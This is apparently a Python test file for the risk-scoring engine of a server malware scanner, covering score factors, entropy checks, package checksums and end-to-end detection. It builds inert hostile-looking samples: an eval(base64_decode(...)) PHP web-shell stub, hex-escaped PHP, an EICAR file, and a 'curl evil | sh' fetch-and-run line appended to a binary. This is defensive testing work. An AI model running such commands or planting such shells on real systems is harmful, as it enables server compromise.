"""Draco Agent D4, the risk engine (docs/adr/0013): every factor, entropy, the package index, and a
suspicious file with no signature found, scored high and recorded, but not moved."""
import base64
import hashlib
import json
import os
import shutil
import tempfile
import time
import unittest

from draco_insomnis.agent.core import Agent, load_config
from draco_insomnis.agent.risk import HIGH_AT, PackageIndex, assess, entropy, level, text_stats

from fake_clamd import FakeClamd, eicar

NOW = 2_000_000_000
OLD = NOW - 30 * 86400


BASE = NOW - 90 * 86400  # the first inventory


def f(path, mode=0o644, first_seen=OLD, result="clean", ent=None, signature=None, run=None):
    return {"path": path, "mode": mode, "first_seen": first_seen, "scan_result": result, "signature": signature, "entropy": ent, "encoded_run": run}


class Factors(unittest.TestCase):
    def test_a_signature_is_100(self):
        self.assertEqual((100, ["signature:Win.Test.EICAR"]), assess(f("/srv/a.txt", result="infected", signature="Win.Test.EICAR"), NOW))

    def test_each_factor(self):
        self.assertEqual((45, ["php_in_uploads"]), assess(f("/var/www/html/wp-content/uploads/2026/12/x.php"), NOW))
        self.assertEqual((35, ["program_in_temp"]), assess(f("/tmp/run.sh"), NOW))
        self.assertEqual((25, ["double_extension:.pdf.exe"]), assess(f("/home/a/invoice.pdf.exe"), NOW))
        self.assertEqual((25, ["obfuscated_script:8000"]), assess(f("/srv/app/x.js", ent=6.0, run=8000), NOW))
        self.assertEqual((15, ["new_program"]), assess(f("/srv/app/new.py", first_seen=NOW - 60), NOW, baseline_at=BASE))
        self.assertEqual((10, ["hidden_script"]), assess(f("/srv/app/.cache.php"), NOW))
        self.assertEqual((10, ["executable_bit"]), assess(f("/srv/data/report.csv", mode=0o755), NOW))
        self.assertEqual((0, ["package_file", "common_copy:7"]), assess(f("/usr/local/bin/tool", mode=0o755), NOW, packaged=True, copies=7))

    def test_factors_add_up_and_are_capped(self):
        score, factors = assess(f("/var/www/uploads/.x.jpg.php", first_seen=NOW - 5, ent=6.1, run=5000), NOW, baseline_at=BASE)
        self.assertEqual(100, score, "45 + 25 + 25 + 15 + 10, capped at 100")
        self.assertEqual("high", level(score))
        self.assertEqual(["php_in_uploads", "double_extension:.jpg.php", "obfuscated_script:5000", "new_program", "hidden_script"], factors)

    def test_what_node_02_flagged_on_day_one_is_not_suspicious(self):
        # 2-dic: these were «medium» on node-02 with the first rules.
        self.assertEqual((0, []), assess(f("/srv/wp/wp-includes/ID3/module.audio.mp3.php"), NOW), "a library's name, outside uploads")
        self.assertEqual((0, []), assess(f("/srv/app/new.py", first_seen=BASE + 60), BASE + 120, baseline_at=BASE), "listed by the first inventory")
        self.assertEqual((0, []), assess(f("/srv/app/new.py", first_seen=NOW - 60), NOW), "no first inventory known: nothing is «new»")
        zh = ("<?php return ['title' => '" + "\u4f60\u597d\u4e16\u754c" * 0 + "你好世界，欢迎使用我们的门户。请检查您的电子邮件。" * 300 + "'];\n").encode("utf-8")
        ent, run = text_stats(zh)
        self.assertEqual((0, []), assess(f("/srv/app/lang/zh/portal.php", ent=ent, run=run), NOW), "a Chinese translation: high entropy as UTF-8, plain as ASCII")
        mini = (b"!function(e,t){'use strict';var n=e.document,r=function(a,b){return a+b},i=[1,2,3].map(function(x){return x*2});"
                b"e.app={render:function(o){return n.createElement(o.tag||'div')},sum:r,list:i}}(window);") * 200
        ent, run = text_stats(mini)
        self.assertLess(run, 400)
        self.assertEqual((0, []), assess(f("/srv/wp/wp-includes/js/dist/edit-site.min.js", ent=ent, run=run), NOW), "minified, not obfuscated")

    def test_double_extensions_that_trick_people(self):
        self.assertEqual(["double_extension:.jpg.exe"], assess(f("/home/a/Downloads/photo.jpg.exe"), NOW)[1])
        self.assertEqual(["double_extension:.pdf.js"], assess(f("/home/a/Downloads/invoice.pdf.js"), NOW)[1])
        self.assertIn("double_extension:.jpg.php", assess(f("/var/www/wp-content/uploads/2026/photo.jpg.php"), NOW)[1])

    def test_plain_files_score_low(self):
        self.assertEqual((0, []), assess(f("/srv/docs/report.pdf"), NOW))
        self.assertEqual("low", level(0))
        self.assertEqual("medium", level(45))


class Entropy(unittest.TestCase):
    def test_entropy(self):
        self.assertEqual(0.0, entropy(b""))
        self.assertEqual(0.0, entropy(b"a" * 1000))
        self.assertGreater(entropy(os.urandom(65536)), 7.9)
        plain = b"<?php echo 'hello world'; if ($a) { return $b; } ?>\n" * 50
        packed = b"<?php eval(base64_decode('" + base64.b64encode(os.urandom(4096)) + b"'));"
        self.assertLess(entropy(plain), 5.0)
        ent, run = text_stats(packed)
        self.assertGreater(ent, 5.5)
        self.assertGreater(run, 5000, "one long base64 run: what obfuscated web shells carry")
        hexed = b"<?php $a=\"" + b"".join(b"\\x%02x" % b for b in os.urandom(300)) + b"\";"
        self.assertGreaterEqual(text_stats(hexed)[1], 400, "or a long run of \\xNN escapes")


class Packages(unittest.TestCase):
    def test_a_file_that_still_matches_its_package(self):
        tmp = tempfile.mkdtemp()
        try:
            target = os.path.join(tmp, "bin", "tool")
            os.makedirs(os.path.dirname(target))
            with open(target, "wb") as fh:
                fh.write(b"#!/bin/sh\necho tool\n")
            info = os.path.join(tmp, "info")
            os.makedirs(info)
            with open(os.path.join(info, "tool.md5sums"), "w") as fh:
                fh.write("%s  %s\n" % (hashlib.md5(b"#!/bin/sh\necho tool\n").hexdigest(), target.lstrip("/")))
            idx = PackageIndex(info)
            self.assertTrue(idx.matches(target))
            with open(target, "ab") as fh:
                fh.write(b"curl evil | sh\n")
            self.assertFalse(PackageIndex(info).matches(target), "changed after the package installed it")
            self.assertFalse(idx.matches("/nowhere"))
        finally:
            shutil.rmtree(tmp)


class EndToEnd(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="draco-risk-")
        self.root = os.path.join(self.tmp, "srv")
        self.uploads = os.path.join(self.root, "wp-content", "uploads")
        os.makedirs(self.uploads)
        self.clamd = FakeClamd()
        cfg = load_config(None)
        cfg.update({"roots": [self.root], "critical": [self.uploads], "db": os.path.join(self.tmp, "a.db"), "quarantine": os.path.join(self.tmp, "q"),
                    "clamd": self.clamd.address, "socket": "", "token_file": os.path.join(self.tmp, "t"), "realtime": False,
                    "dpkg_info": os.path.join(self.tmp, "no-dpkg")})
        self.agent = Agent(cfg)

    def tearDown(self):
        self.agent.store.close()
        self.clamd.close()
        shutil.rmtree(self.tmp, ignore_errors=True)

    def write(self, rel, data):
        p = os.path.join(self.root, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as fh:
            fh.write(data)
        return p

    def test_an_obfuscated_php_in_uploads_is_high_risk_without_a_signature(self):
        shell = self.write("wp-content/uploads/2026/12/thumb.php", b"<?php eval(base64_decode('" + base64.b64encode(os.urandom(6000)) + b"'));")
        plain = self.write("docs/readme.txt", b"just a text\n")
        self.agent.cycle()
        rows = {r["path"]: r for r in self.agent.store.all("SELECT path, scan_result, risk_score, risk_factors FROM draco_files")}
        self.assertEqual("clean", rows[shell]["scan_result"], "no signature for it")
        self.assertGreaterEqual(rows[shell]["risk_score"], HIGH_AT)
        self.assertIn("php_in_uploads", rows[shell]["risk_factors"])
        self.assertIn("obfuscated_script", rows[shell]["risk_factors"])
        self.assertEqual(0, rows[plain]["risk_score"])
        ev = self.agent.store.all("SELECT data FROM draco_events WHERE kind = 'risk_high'")
        self.assertEqual(1, len(ev))
        self.assertEqual(shell, json.loads(ev[0]["data"])["path"])
        s = self.agent.summary()
        self.assertEqual(1, s["highRisk"])
        self.assertEqual(0, s["threatsDetected"])
        self.assertTrue(os.path.exists(shell), "nothing is moved")
        top = self.agent.top_risk()
        self.assertEqual(shell, top[0]["path"])
        self.agent.cycle()
        self.assertEqual(1, len(self.agent.store.all("SELECT 1 FROM draco_events WHERE kind = 'risk_high'")), "recorded once, not at every pass")

    def test_an_infected_file_is_100(self):
        bad = self.write("wp-content/uploads/e.bin", eicar())
        self.agent.cycle()
        fid = self.agent.store.one("SELECT id FROM draco_files WHERE path = ?", (bad,))["id"]
        r = self.agent.risk(fid)
        self.assertEqual(100, r["score"])
        self.assertEqual("high", r["level"])
        self.assertTrue(r["factors"][0].startswith("signature:"))
        self.assertEqual(0, self.agent.summary()["highRisk"], "an infected file counts as a threat, not as high risk")

    def test_files_listed_before_the_risk_engine_are_scored_later(self):
        p = self.write("tmp-like/run.sh", b"#!/bin/sh\n")
        self.agent.cycle()
        self.agent.store.run("UPDATE draco_files SET risk_factors = NULL, risk_score = 0, mode = 0, entropy = NULL")
        self.assertEqual(1, self.agent.rescore_pending())
        r = self.agent.store.one("SELECT risk_factors, mode FROM draco_files WHERE path = ?", (p,))
        self.assertIsNotNone(r["risk_factors"])
        self.assertNotEqual(0, r["mode"], "the mode is read again for rows from before the migration")


if __name__ == "__main__":
    unittest.main()
